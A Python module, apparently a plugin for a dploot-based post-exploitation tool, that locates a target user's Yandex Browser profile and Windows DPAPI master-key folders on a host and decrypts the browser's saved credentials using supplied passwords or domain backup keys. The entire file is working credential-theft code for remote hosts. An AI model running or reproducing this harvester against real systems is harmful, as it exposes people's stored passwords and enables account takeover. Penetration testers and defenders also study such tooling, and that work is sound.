import os
import glob
from .base import BaseModule
from .core.yandex_core import decrypt_yandex_profile


class Module(BaseModule):
    name = "yandex"
    description = "Yandex Browser (dploot)"

    def process(self, ip, user, user_dir):
        root = self.user_root(ip, user)
        yandex_base = os.path.join(root, 'AppData', 'Local', 'Yandex', 'YandexBrowser', 'User Data')
        if not os.path.isdir(yandex_base):
            self.log_info(f"yandex: no User Data at {yandex_base}")
            return None

        self.log_info(f"yandex: scanning {yandex_base}")

        local_state = os.path.join(yandex_base, 'Local State')
        if not os.path.isfile(local_state) or os.path.getsize(local_state) == 0:
            self.log_info(f"yandex: no Local State in {yandex_base}")
            return None

        protect_base = os.path.join(root, 'AppData', 'Roaming', 'Microsoft', 'Protect')
        protect_dirs = glob.glob(os.path.join(protect_base, 'S-1-5-*'))
        if not protect_dirs:
            self.log_info(f"yandex: no Protect dirs in {protect_base}")
            return None

        res, err = decrypt_yandex_profile(
            yandex_base, protect_dirs, self.creds, self.backup_keys,
            self.log_info, self.log_debug
        )

        if err:
            self.log_info(f"yandex: {err}")
            return None

        if res:
            self.log_info(f"yandex: decrypted {len(res)} entries")
        else:
            self.log_info("yandex: decrypted, but no credentials found")

        return res
